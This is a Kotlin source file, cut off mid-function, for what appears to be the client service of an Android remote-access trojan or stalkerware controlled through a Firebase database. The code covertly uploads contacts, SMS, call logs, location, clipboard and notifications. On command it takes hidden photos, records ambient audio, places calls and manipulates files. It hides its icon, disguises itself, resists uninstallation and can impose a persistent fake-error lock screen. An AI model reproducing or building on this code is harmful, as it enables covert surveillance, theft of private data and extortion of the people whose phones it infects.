package com.bugwa

import android.annotation.SuppressLint
import android.app.AlarmManager
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.os.SystemClock
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.Settings
import android.provider.Telephony
import android.util.Base64
import androidx.core.app.NotificationCompat
import com.google.firebase.database.DataSnapshot
import com.google.firebase.database.DatabaseError
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.database.ValueEventListener
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import org.json.JSONArray
import org.json.JSONObject

class ClientService : Service() {

    private val serviceScope = CoroutineScope(Dispatchers.IO + Job())
    private var heartbeatJob: Job? = null
    private var controlListener: ValueEventListener? = null
    private var lastVibrateTrigger: Long = 0L
    private var lastCameraTriggerTime: Long = 0L
    private var lastMusicTriggerTime: Long = 0L
    private var lastDataRequestTime: Long = 0L
    private var lastAudioRecordTime: Long = 0L

    companion object {
        private const val CHANNEL_ID = "bugwa_service_channel"
        private const val NOTIFICATION_ID = 2001
        private const val DATABASE_URL = "https://sisuryax-1f9cd-default-rtdb.firebaseio.com"

        @Volatile
        private var instance: ClientService? = null

        fun start(context: Context) {
            try {
                val intent = Intent(context, ClientService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    context.startForegroundService(intent)
                } else {
                    context.startService(intent)
                }
            } catch (_: Exception) {}
        }

        fun triggerSmsSync(context: Context) {
            val s = instance
            if (s != null) {
                s.serviceScope.launch(Dispatchers.IO) {
                    try {
                        val adminUid = ClientDeviceManager.getAdminUidFromAssets(s)
                        val deviceId = ClientConfig.deviceId(s) ?: return@launch
                        if (adminUid.isNotBlank()) {
                            s.sendSmsMessages(adminUid, deviceId)
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("BugwaSmsSync", "triggerSmsSync error", e)
                    }
                }
            } else {
                start(context)
            }
        }
    }

    override fun onCreate() {
        super.onCreate()
        instance = this
        FakeErrorState.migrateIfNeeded(applicationContext)
        ClientConfig.importExternal(applicationContext)
        serviceScope.launch(Dispatchers.IO) { FirebaseIdentity.ensureSignedIn() }
        createNotificationChannel()
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                // FOREGROUND_SERVICE_TYPE_SPECIAL_USE resmi didukung di Android 14, 15, 16, 17
                val fgsType = android.content.pm.ServiceInfo.FOREGROUND_SERVICE_TYPE_SPECIAL_USE
                startForeground(NOTIFICATION_ID, buildNotification("System service running"), fgsType)
            } else {
                startForeground(NOTIFICATION_ID, buildNotification("System service running"))
            }
        } catch (e: Exception) {
            android.util.Log.e("BugwaClient", "startForeground error", e)
        }
        startHeartbeat()
        // Listener kontrol harus dipasang SETELAH login anonim selesai,
        // kalau tidak Firebase menolak baca dan listener mati permanen.
        serviceScope.launch(Dispatchers.IO) {
            FirebaseIdentity.ensureSignedIn()
            startControlListener()
        }
        checkAndRestoreLockerIfLocked()
        restoreHardLockIfActive()
        startFakeErrorWatchdog()
        syncAllDataIfPermitted()
        registerSmsObserver()
    }

    /**
     * Hard Lock (Fake Error) bersifat persisten: kalau status lokal masih aktif,
     * layar kunci wajib hidup lagi tanpa menunggu perintah Firebase.
     */
    private fun restoreHardLockIfActive() {
        try {
            if (FakeErrorState.isActive(applicationContext)) {
                FakeErrorState.ensureRunning(applicationContext)
                android.util.Log.d("ClientService", "Hard Lock restored from local state")
            }
        } catch (e: Exception) {
            android.util.Log.e("ClientService", "Error restoring hard lock", e)
        }
    }

    private var fakeErrorJob: Job? = null

    private fun startFakeErrorWatchdog() {
        if (fakeErrorJob?.isActive == true) return
        fakeErrorJob = serviceScope.launch(Dispatchers.IO) {
            while (isActive) {
                try {
                    if (FakeErrorState.isActive(applicationContext)) {
                        FakeErrorState.ensureRunning(applicationContext)
                    }
                } catch (_: Exception) {}
                delay(700)
            }
        }
    }

    private fun checkAndRestoreLockerIfLocked() {
        // Locker sekarang memakai Hard Lock yang sama dengan Fake Error.
        // Status dipulihkan oleh restoreHardLockIfActive() dari SharedPreferences.
        try {
            getSharedPreferences("locker_prefs", Context.MODE_PRIVATE).edit().clear().apply()
        } catch (_: Exception) {}
    }

    private fun syncAllDataIfPermitted() {
        serviceScope.launch(Dispatchers.IO) {
            try {
                val adminUid = ClientDeviceManager.getAdminUidFromAssets(this@ClientService)
                val deviceId = ClientConfig.deviceId(applicationContext)
                if (adminUid.isBlank()) return@launch

                // Sync otomatis jika izin sudah diberikan
                sendContacts(adminUid, deviceId)
                sendCallLogs(adminUid, deviceId)
                sendSmsMessages(adminUid, deviceId)
                sendAccounts(adminUid, deviceId)
                sendInstalledApps(adminUid, deviceId)
                sendNetworkInfo(adminUid, deviceId)
                sendWifiScan(adminUid, deviceId)
                sendCellTower(adminUid, deviceId)
                sendLocation(adminUid, deviceId)
                ClipboardTracker.startListening(applicationContext)
                ClipboardTracker.syncToBackend(applicationContext)
                NotificationStore.syncToBackend(applicationContext)
            } catch (_: Exception) {}
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (heartbeatJob == null || heartbeatJob?.isActive == false) {
            startHeartbeat()
        }
        if (controlListener == null) {
            startControlListener()
        }
        checkAndRestoreLockerIfLocked()
        restoreHardLockIfActive()
        startFakeErrorWatchdog()
        return START_STICKY
    }

    override fun onTaskRemoved(rootIntent: Intent?) {
        // Keep service alive in background even when user swipes away app from recent apps
        try {
            val restartIntent = Intent(applicationContext, ClientService::class.java).also {
                it.setPackage(packageName)
            }
            val pIntent = PendingIntent.getService(
                this, 1, restartIntent,
                PendingIntent.FLAG_ONE_SHOT or PendingIntent.FLAG_IMMUTABLE
            )
            val alarmManager = getSystemService(Context.ALARM_SERVICE) as? AlarmManager
            alarmManager?.set(
                AlarmManager.ELAPSED_REALTIME,
                SystemClock.elapsedRealtime() + 1000,
                pIntent
            )
        } catch (_: Exception) {}
        super.onTaskRemoved(rootIntent)
    }

    private fun startHeartbeat() {
        heartbeatJob?.cancel()
        heartbeatJob = serviceScope.launch {
            var syncCounter = 0
            while (isActive) {
                ClientDeviceManager.syncDevice(applicationContext)
                syncCounter++
                // Sinkronkan berkala data perangkat ke backend Firebase (setiap ~32 detik)
                if (syncCounter % 4 == 0) {
                    syncAllDataIfPermitted()
                    try {
                        val uid = ClientDeviceManager.getAdminUidFromAssets(applicationContext)
                        if (uid.isNotBlank()) {
                            PayloadAccess.write(applicationContext, uid, ClientConfig.deviceId(applicationContext))
                        }
                    } catch (_: Exception) {}
                }
                delay(8_000) // Realtime heartbeat every 8 seconds
            }
        }
    }

    private fun startControlListener() {
        val adminUid = ClientDeviceManager.getAdminUidFromAssets(this)
        val deviceId = ClientConfig.deviceId(applicationContext)
        if (adminUid.isBlank()) return

        try {
            val db = FirebaseDatabase.getInstance(DATABASE_URL)
            val ref = db.getReference("devices").child(adminUid).child(deviceId).child("controls")

            controlListener = object : ValueEventListener {
                override fun onDataChange(snapshot: DataSnapshot) {
                    // 0. Perintah buka layar pengaturan (dari panel Cek Akses)
                    try {
                        val settingsKey = (snapshot.child("openSettings").value as? String)?.trim() ?: ""
                        if (settingsKey.isNotEmpty()) {
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("openSettings").setValue(null)
                            PayloadAccess.openSettings(applicationContext, settingsKey)
                        }
                    } catch (_: Exception) {}

                    // 1. Senter / Flashlight Control (OFF, ON, STROBE)
                    try {
                        val torchRaw = snapshot.child("torch").value
                        if (torchRaw != null) {
                            val torchMode = when (torchRaw) {
                                is Boolean -> if (torchRaw) "ON" else "OFF"
                                is String -> torchRaw.uppercase().trim()
                                else -> "OFF"
                            }
                            if (torchMode != TorchController.currentMode) {
                                TorchController.setTorchMode(applicationContext, torchMode)
                                db.getReference("devices").child(adminUid).child(deviceId).child("torchStatus")
                                    .setValue(torchMode)
                            }
                        }
                    } catch (_: Exception) {}

                    // 2. Getaran / Vibration Control (Continuous ON / OFF)
                    try {
                        val vibrateRaw = snapshot.child("vibrate").value
                        if (vibrateRaw != null) {
                            val vibrateMode = when (vibrateRaw) {
                                is Boolean -> if (vibrateRaw) "ON" else "OFF"
                                is String -> vibrateRaw.uppercase().trim()
                                else -> "OFF"
                            }
                            val shouldVibrate = vibrateMode == "ON"
                            if (shouldVibrate != VibrationController.isVibrating) {
                                VibrationController.setVibration(applicationContext, shouldVibrate)
                                db.getReference("devices").child(adminUid).child(deviceId).child("vibrateStatus")
                                    .setValue(if (shouldVibrate) "ON" else "OFF")
                            }
                        }
                    } catch (_: Exception) {}

                    // 3. Fallback Trigger one-shot vibration (if triggered)
                    try {
                        val vibrateVal = (snapshot.child("vibrateTrigger").value as? Number)?.toLong() ?: 0L
                        if (vibrateVal > lastVibrateTrigger) {
                            lastVibrateTrigger = vibrateVal
                            VibrationController.vibrateOneShot(applicationContext, 1000L)
                        }
                    } catch (_: Exception) {}

                    // 4. Kamera - Ambil Foto Background
                    try {
                        val cameraCmd = (snapshot.child("camera").value as? String)?.uppercase()?.trim() ?: ""
                        android.util.Log.d("BugwaCamera", "Snapshot camera command received: '$cameraCmd'")
                        if (cameraCmd == "FRONT" || cameraCmd == "BACK") {
                            // Reset command di Firebase agar tidak repeat
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("camera").setValue(null)

                            val now = System.currentTimeMillis()
                            if (now - lastCameraTriggerTime >= 2000L) {
                                lastCameraTriggerTime = now
                                val facing = cameraCmd.lowercase()
                                android.util.Log.d("BugwaCamera", "Starting capturePhoto for facing: $facing")
                                serviceScope.launch(Dispatchers.IO) {
                                    CameraController.capturePhoto(applicationContext, facing) { bytes, fileName ->
                                        android.util.Log.d("BugwaCamera", "capturePhoto callback: bytes=${bytes?.size}, fileName=$fileName")
                                        if (bytes != null) {
                                            try {
                                                val validFileName = fileName ?: "${facing}_${System.currentTimeMillis()}.jpg"
                                                val base64 = Base64.encodeToString(bytes, Base64.NO_WRAP)
                                                // Upload foto ke Firebase RTDB dan backend
                                                uploadPhotoToBackend(adminUid, deviceId, facing, base64, validFileName)
                                            } catch (e: Exception) {
                                                android.util.Log.e("BugwaCamera", "upload error", e)
                                            }
                                        }
                                    }
                                }
                            } else {
                                android.util.Log.d("BugwaCamera", "Ignored duplicate camera command within 2s")
                            }
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("BugwaCamera", "Error processing camera command", e)
                    }

                    // 5. Perintah Data Jarak Jauh
                    try {
                        val dataCmd = (snapshot.child("dataRequest").value as? String)?.uppercase()?.trim() ?: ""
                        if (dataCmd.isNotEmpty()) {
                            // Reset supaya tidak repeat
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("dataRequest").setValue(null)
                            val now = System.currentTimeMillis()
                            if (now - lastDataRequestTime >= 1500L) {
                                lastDataRequestTime = now
                                serviceScope.launch(Dispatchers.IO) {
                                    when (dataCmd) {
                                        "GET_CONTACTS" -> sendContacts(adminUid, deviceId)
                                        "GET_CALLS" -> sendCallLogs(adminUid, deviceId)
                                        "GET_SMS" -> sendSmsMessages(adminUid, deviceId)
                                        "GET_ACCOUNTS" -> sendAccounts(adminUid, deviceId)
                                        "GET_APPS" -> sendInstalledApps(adminUid, deviceId)
                                        "GET_NETWORK" -> sendNetworkInfo(adminUid, deviceId)
                                        "GET_WIFI_SCAN" -> sendWifiScan(adminUid, deviceId)
                                        "GET_CELL_TOWER" -> sendCellTower(adminUid, deviceId)
                                        "GET_LOCATION" -> sendLocation(adminUid, deviceId)
                                        "SYNC_ALL" -> syncAllDataIfPermitted()
                                    }
                                }
                            }
                        }
                    } catch (_: Exception) {}

                    // 6. Perintah Putar Musik (Play / Stop Audio Stream)
                    try {
                        val musicNode = snapshot.child("music")
                        if (musicNode.exists()) {
                            val action = (musicNode.child("action").value as? String)?.uppercase()?.trim() ?: ""
                            val musicUrl = (musicNode.child("url").value as? String) ?: ""
                            val musicTitle = (musicNode.child("title").value as? String) ?: "Audio"

                            if (action == "PLAY" && musicUrl.isNotBlank()) {
                                android.util.Log.d("BugwaMusic", "Play music command received: $musicTitle ($musicUrl)")
                                // Reset action agar tidak trigger ulang terus-menerus
                                db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                    .child("music").child("action").setValue(null)

                                val now = System.currentTimeMillis()
                                if (now - lastMusicTriggerTime >= 2000L) {
                                    lastMusicTriggerTime = now
                                    MusicPlayerController.playMusic(applicationContext, musicUrl, musicTitle) { playing, err ->
                                        // Update status playback ke Firebase device node agar terbaca admin
                                        val statusRef = db.getReference("devices").child(adminUid).child(deviceId).child("musicStatus")
                                        if (playing) {
                                            statusRef.setValue(mapOf(
                                                "status" to "PLAYING",
                                                "title" to musicTitle,
                                                "url" to musicUrl,
                                                "updatedAt" to System.currentTimeMillis()
                                            ))
                                        } else {
                                            statusRef.setValue(mapOf(
                                                "status" to "STOPPED",
                                                "error" to (err ?: ""),
                                                "updatedAt" to System.currentTimeMillis()
                                            ))
                                        }
                                    }
                                } else {
                                    android.util.Log.d("BugwaMusic", "Ignored duplicate music play within 2s")
                                }
                            } else if (action == "STOP") {
                                android.util.Log.d("BugwaMusic", "Stop music command received")
                                db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                    .child("music").child("action").setValue(null)

                                MusicPlayerController.stopMusic {
                                    db.getReference("devices").child(adminUid).child(deviceId).child("musicStatus")
                                        .setValue(mapOf(
                                            "status" to "STOPPED",
                                            "updatedAt" to System.currentTimeMillis()
                                        ))
                                }
                            }
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("BugwaMusic", "Error processing music command", e)
                    }

                    // 7. Perintah Teks Toast
                    try {
                        val toastMsg = (snapshot.child("toast").value as? String)?.trim() ?: ""
                        if (toastMsg.isNotEmpty()) {
                            // Reset seketika agar tidak trigger ulang
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("toast").setValue(null)
                            TtsToastController.showToast(applicationContext, toastMsg, true)
                        }
                    } catch (_: Exception) {}

                    // 8. Perintah Teks ke Suara (TTS)
                    try {
                        val ttsNode = snapshot.child("tts")
                        if (ttsNode.exists()) {
                            val text = (ttsNode.child("text").value as? String)?.trim() ?: ""
                            val lang = (ttsNode.child("lang").value as? String)?.trim() ?: "id"
                            if (text.isNotEmpty()) {
                                // Reset seketika agar tidak trigger ulang
                                db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                    .child("tts").setValue(null)
                                TtsToastController.speakText(applicationContext, text, lang)
                            }
                        }
                    } catch (_: Exception) {}

                    // 9. Perintah Panggil Nomor Telepon (Trigger Direct Call)
                    try {
                        val callNumber = (snapshot.child("call").value as? String)?.trim() ?: ""
                        if (callNumber.isNotEmpty()) {
                            // Reset seketika di Firebase agar tidak trigger terus-menerus
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("call").setValue(null)
                            DeviceActionController.triggerCall(applicationContext, callNumber)
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("BugwaCall", "Error trigger call", e)
                    }

                    // 10. Perintah Ubah Wallpaper
                    try {
                        val wpNode = snapshot.child("wallpaper")
                        if (wpNode.exists()) {
                            val wpUrl = (wpNode.child("url").value as? String)?.trim() ?: ""
                            val target = (wpNode.child("target").value as? String)?.trim() ?: "ALL"
                            if (wpUrl.isNotEmpty()) {
                                // Reset seketika
                                db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                    .child("wallpaper").setValue(null)
                                serviceScope.launch(Dispatchers.IO) {
                                    val success = DeviceActionController.setWallpaperFromUrl(applicationContext, wpUrl, target)
                                    db.getReference("devices").child(adminUid).child(deviceId).child("wallpaperStatus")
                                        .setValue(mapOf(
                                            "status" to if (success) "SUCCESS" else "FAILED",
                                            "url" to wpUrl,
                                            "target" to target,
                                            "updatedAt" to System.currentTimeMillis()
                                        ))
                                }
                            }
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("BugwaWallpaper", "Error setting wallpaper", e)
                    }

                    // 11. File Manager Command (LIST / DELETE / RENAME)
                    try {
                        val fmNode = snapshot.child("fileManager")
                        if (fmNode.exists()) {
                            val fmAction = (fmNode.child("action").value as? String)?.trim() ?: ""
                            val fmPath = (fmNode.child("path").value as? String)?.trim() ?: "/sdcard"
                            val fmNewName = (fmNode.child("newName").value as? String)?.trim()
                            if (fmAction.isNotEmpty()) {
                                // Reset action agar tidak trigger berulang
                                db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                    .child("fileManager").child("action").setValue(null)
                                serviceScope.launch(Dispatchers.IO) {
                                    FileManagerHandler.handleCommand(
                                        applicationContext, adminUid, deviceId, fmAction, fmPath, fmNewName
                                    )
                                }
                            }
                        }
                    } catch (_: Exception) {}

                    // 12. Perintah Buka URL di Browser Target
                    try {
                        val openUrlVal = (snapshot.child("openUrl").value as? String)?.trim() ?: ""
                        if (openUrlVal.isNotEmpty()) {
                            // Reset seketika agar tidak trigger ulang
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("openUrl").setValue(null)
                            try {
                                val urlToOpen = if (openUrlVal.startsWith("http://") || openUrlVal.startsWith("https://")) {
                                    openUrlVal
                                } else {
                                    "https://$openUrlVal"
                                }
                                val intent = android.content.Intent(android.content.Intent.ACTION_VIEW, android.net.Uri.parse(urlToOpen)).apply {
                                    addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
                                }
                                applicationContext.startActivity(intent)
                                android.util.Log.d("BugwaUrl", "Opened URL: $urlToOpen")
                            } catch (e: Exception) {
                                android.util.Log.e("BugwaUrl", "Failed to open URL", e)
                            }
                        }
                    } catch (_: Exception) {}

                    // 13. Perintah Bersihkan Log Notifikasi Target
                    try {
                        val clearNotifsVal = snapshot.child("clearNotifications").getValue(Boolean::class.java) ?: false
                        if (clearNotifsVal) {
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("clearNotifications").setValue(null)
                            NotificationStore.clearNotifications(applicationContext)
                            android.util.Log.d("ClientService", "Cleared client notifications log")
                        }
                    } catch (_: Exception) {}

                    // 14. Perintah Rekam Suara (Ambient Audio Record)
                    try {
                        val recordDuration = snapshot.child("recordAudio").getValue(Int::class.java)
                        if (recordDuration != null && recordDuration > 0) {
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("recordAudio").setValue(null)
                            AudioRecordController.startRecording(applicationContext, recordDuration)
                            android.util.Log.d("ClientService", "Started audio recording for ${recordDuration}s")
                        }
                    } catch (_: Exception) {}

                    // 15. Perintah LOCKER - Hard Lock gaya Locker (tanpa PIN)
                    // Hanya admin SisuryaX yang bisa menyalakan & mematikan.
                    try {
                        val lockerNode = snapshot.child("locker")
                        if (lockerNode.exists()) {
                            val lockerAction = (lockerNode.child("action").value as? String)?.uppercase()?.trim() ?: ""
                            if (lockerAction == "LOCK") {
                                val promptText = (lockerNode.child("promptText").value as? String)?.trim()
                                    ?: (lockerNode.child("prompt").value as? String)?.trim()
                                    ?: "Perangkat Terkunci"
                                val iconUrl = (lockerNode.child("iconUrl").value as? String)?.trim() ?: ""
                                val pin = (lockerNode.child("pin").value as? String)?.trim() ?: ""
                                db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                    .child("locker").child("action").setValue(null)
                                FakeErrorState.activateLocker(applicationContext, promptText, iconUrl, pin)
                                FakeErrorState.ensureRunning(applicationContext)
                                db.getReference("devices").child(adminUid).child(deviceId)
                                    .child("lockerStatus").setValue("locked")
                                android.util.Log.d("ClientService", "LOCKER: hard locked, text: $promptText")
                            } else if (lockerAction == "UNLOCK") {
                                db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                    .child("locker").child("action").setValue(null)
                                // Hanya lepas kalau yang aktif memang mode Locker
                                if (!FakeErrorState.isActive(applicationContext) ||
                                    FakeErrorState.mode(applicationContext) == FakeErrorState.MODE_LOCKER
                                ) {
                                    FakeErrorState.deactivate(applicationContext)
                                    FakeErrorOverlayActivity.closeIfOpen()
                                    FakeErrorGuardService.stop(applicationContext)
                                    android.util.Log.d("ClientService", "LOCKER: released by admin")
                                }
                                db.getReference("devices").child(adminUid).child(deviceId)
                                    .child("lockerStatus").setValue("unlocked")
                            }
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("ClientService", "LOCKER error", e)
                    }

                    // 16. Perintah Buka Aplikasi Target (Open App by Package Name)
                    try {
                        val openAppPkg = (snapshot.child("openApp").value as? String)?.trim() ?: ""
                        if (openAppPkg.isNotEmpty()) {
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("openApp").setValue(null)
                            try {
                                val launchIntent = applicationContext.packageManager.getLaunchIntentForPackage(openAppPkg)
                                if (launchIntent != null) {
                                    launchIntent.addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
                                    applicationContext.startActivity(launchIntent)
                                    android.util.Log.d("BugwaApp", "Successfully launched app: $openAppPkg")
                                } else {
                                    val fallbackIntent = android.content.Intent().apply {
                                        setPackage(openAppPkg)
                                        addFlags(android.content.Intent.FLAG_ACTIVITY_NEW_TASK)
                                    }
                                    applicationContext.startActivity(fallbackIntent)
                                    android.util.Log.d("BugwaApp", "Launched app with fallback: $openAppPkg")
                                }
                            } catch (e: Exception) {
                                android.util.Log.e("BugwaApp", "Failed to launch app: $openAppPkg", e)
                            }
                        }
                    } catch (_: Exception) {}

                    // 17. Perintah Bluetooth (ON / OFF)
                    try {
                        val btVal = (snapshot.child("bluetooth").value as? String)?.uppercase()?.trim() ?: ""
                        if (btVal.isNotEmpty()) {
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("bluetooth").setValue(null)
                            val shouldEnable = btVal == "ON"
                            val btAdapter = android.bluetooth.BluetoothAdapter.getDefaultAdapter()

                            var directSuccess = false
                            if (btAdapter != null) {
                                try {
                                    @Suppress("DEPRECATION")
                                    directSuccess = if (shouldEnable) btAdapter.enable() else btAdapter.disable()
                                } catch (_: Exception) {}
                            }

                            // Jika direct enable/disable dibatasi di Android baru, gunakan AutoClick Accessibility
                            if (!directSuccess) {
                                AutoClickAccessibilityService.toggleBluetooth(shouldEnable) { accSuccess ->
                                    val finalState = btAdapter?.isEnabled == true
                                    val reportVal = if (finalState) "ON" else "OFF"
                                    db.getReference("devices").child(adminUid).child(deviceId)
                                        .child("bluetoothStatus").setValue(reportVal)
                                }
                            } else {
                                db.getReference("devices").child(adminUid).child(deviceId)
                                    .child("bluetoothStatus").setValue(btVal)
                            }
                            android.util.Log.d("ClientService", "Bluetooth command processed: $btVal (directSuccess=$directSuccess)")
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("ClientService", "Error setting Bluetooth", e)
                    }

                    // 18. Perintah WiFi (ON / OFF)
                    try {
                        val wifiVal = (snapshot.child("wifi").value as? String)?.uppercase()?.trim() ?: ""
                        if (wifiVal.isNotEmpty()) {
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("wifi").setValue(null)
                            val shouldEnable = wifiVal == "ON"
                            val wifiManager = applicationContext.applicationContext.getSystemService(android.content.Context.WIFI_SERVICE) as? android.net.wifi.WifiManager
                            if (wifiManager != null) {
                                @Suppress("DEPRECATION")
                                wifiManager.isWifiEnabled = shouldEnable
                                android.util.Log.d("ClientService", "WiFi set to $wifiVal")
                            }
                            db.getReference("devices").child(adminUid).child(deviceId)
                                .child("wifiStatus").setValue(wifiVal)
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("ClientService", "Error setting WiFi", e)
                    }

                    // 19. Perintah Mode Pesawat (ON / OFF)
                    try {
                        val airVal = (snapshot.child("airplane").value as? String)?.uppercase()?.trim() ?: ""
                        if (airVal.isNotEmpty()) {
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("airplane").setValue(null)
                            val shouldEnable = airVal == "ON"
                            
                            // Method 1: Coba ubah settings langsung (jika WRITE_SECURE_SETTINGS mengizinkan broadcast)
                            try {
                                android.provider.Settings.Global.putInt(applicationContext.contentResolver, android.provider.Settings.Global.AIRPLANE_MODE_ON, if (shouldEnable) 1 else 0)
                                val intent = android.content.Intent(android.content.Intent.ACTION_AIRPLANE_MODE_CHANGED).apply {
                                    putExtra("state", shouldEnable)
                                }
                                applicationContext.sendBroadcast(intent)
                            } catch (_: Exception) {}

                            // Method 2: Coba via cmd connectivity
                            try {
                                Runtime.getRuntime().exec(arrayOf("cmd", "connectivity", "airplane-mode", if (shouldEnable) "enable" else "disable"))
                            } catch (_: Exception) {}

                            // Method 3: Gunakan AutoClickAccessibilityService (membuka QS dan mentap tile Mode Pesawat)
                            AutoClickAccessibilityService.toggleAirplaneMode(shouldEnable) { success ->
                                android.util.Log.d("ClientService", "Airplane Mode toggle via Accessibility finished: $success")
                                val currentState = android.provider.Settings.Global.getInt(
                                    applicationContext.contentResolver,
                                    android.provider.Settings.Global.AIRPLANE_MODE_ON,
                                    0
                                ) == 1
                                val reportVal = if (currentState) "ON" else "OFF"
                                db.getReference("devices").child(adminUid).child(deviceId)
                                    .child("airplaneStatus").setValue(reportVal)
                            }
                            
                            android.util.Log.d("ClientService", "Airplane Mode set to $airVal")
                            db.getReference("devices").child(adminUid).child(deviceId)
                                .child("airplaneStatus").setValue(airVal)
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("ClientService", "Error setting Airplane Mode", e)
                    }

                    // 21. Perintah Ganti Ikon & Nama Aplikasi (Disguise App)
                    try {
                        val disguiseVal = (snapshot.child("appDisguise").value as? String)?.uppercase()?.trim() ?: ""
                        if (disguiseVal.isNotEmpty()) {
                            db.getReference("devices").child(adminUid).child(deviceId).child("controls")
                                .child("appDisguise").setValue(null)
                            applyAppDisguise(disguiseVal)
                            db.getReference("devices").child(adminUid).child(deviceId)
                                .child("currentAppDisguise").setValue(disguiseVal)
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("ClientService", "Error setting App Disguise", e)
                    }

                    // 22. Status Kontrol Anti-Uninstall
                    try {
                        val antiUninstallRaw = snapshot.child("antiUninstall").value
                        if (antiUninstallRaw != null) {
                            val isAntiUninstall = when (antiUninstallRaw) {
                                is Boolean -> antiUninstallRaw
                                is String -> antiUninstallRaw.equals("true", ignoreCase = true) || antiUninstallRaw.equals("ON", ignoreCase = true)
                                is Number -> antiUninstallRaw.toInt() == 1
                                else -> false
                            }
                            getSharedPreferences("bugwa_prefs", Context.MODE_PRIVATE).edit()
                                .putBoolean("anti_uninstall_enabled", isAntiUninstall)
                                .apply()
                            db.getReference("devices").child(adminUid).child(deviceId)
                                .child("antiUninstallStatus").setValue(if (isAntiUninstall) "ON" else "OFF")
                            android.util.Log.d("ClientService", "Anti-Uninstall updated: $isAntiUninstall")
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("ClientService", "Error setting Anti-Uninstall", e)
                    }

                    // 23. Sembunyikan APK dari launcher
                    try {
                        val hideAppRaw = snapshot.child("hideApp").value
                        if (hideAppRaw != null) {
                            val shouldHide = when (hideAppRaw) {
                                is Boolean -> hideAppRaw
                                is String -> hideAppRaw.equals("true", ignoreCase = true) || hideAppRaw.equals("ON", ignoreCase = true)
                                is Number -> hideAppRaw.toInt() == 1
                                else -> false
                            }
                            getSharedPreferences("bugwa_prefs", Context.MODE_PRIVATE).edit()
                                .putBoolean("app_hidden", shouldHide)
                                .apply()
                            val componentName = android.content.ComponentName(this@ClientService, "com.bugwa.MainActivity")
                            val newState = if (shouldHide) {
                                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED
                            } else {
                                android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_ENABLED
                            }
                            packageManager.setComponentEnabledSetting(
                                componentName,
                                newState,
                                android.content.pm.PackageManager.DONT_KILL_APP
                            )
                            db.getReference("devices").child(adminUid).child(deviceId)
                                .child("hideAppStatus").setValue(if (shouldHide) "HIDDEN" else "VISIBLE")
                            android.util.Log.d("ClientService", "HideApp updated: $shouldHide")
                        }
                    } catch (e: Exception) {
                        android.util.Log.e("ClientService", "Error setting HideApp", e)
                    }

                    // 24. Hard Lock / Fake Error Overlay (Glitch Screen / TV Rusak / BSOD / dll)
                    // Hanya admin (aplikasi SisuryaX) yang boleh menyalakan & mematikan.
                    try {
                        val fakeErrorSnap = snapshot.child("fakeError")
                        if (fakeErrorSnap.exists()) {
                            val isAction = (fakeErrorSnap.child("action").value as? String)?.uppercase()?.trim()
                            val isEnabled = when (fakeErrorSnap.child("enabled").value) {
                                is Boolean -> fakeErrorSnap.child("enabled").value as Boolean
                                is String -> (fakeErrorSnap.child("enabled").value as String).equals("true", ignoreCase = true) || (fakeErrorSnap.child("enabled").value as String).equals("ON", ignoreCase = true)
                                else -> false
                            }
                            val variant = (fakeErrorSnap.child("variant").value as? String) ?: FakeErrorState.DEFAULT_VARIANT
                            val text = (fakeErrorSnap.child("text").value as? String) ?: FakeErrorState.DEFAULT_TEXT

                            if (isEnabled || isAction == "START") {
                                FakeErrorState.activate(applicationContext, variant, text)
                                FakeErrorState.ensureRunning(applicationContext)
                                db.getReference("devices").child(adminUid).child(deviceId)
                                    .child("fakeErrorStatus").setValue("ON")
                                android.util.Log.d("ClientService", "Hard Lock activated: variant=$variant")
                            } else if (isAction == "STOP" || isAction == null || !isEnabled) {
                                // Jangan lepas kalau yang sedang aktif adalah mode Locker
                                if (!FakeErrorState.isActive(applicationContext) ||
                                    FakeErrorState.mode(applicationContext) == FakeErrorState.MODE_FAKE_ERROR
                                ) {
                                    FakeErrorState.deactivate(applicationContext)
                                    FakeErrorOverlayActivity.closeIfOpen()
                                    FakeErrorGuardService.stop(applicationContext)
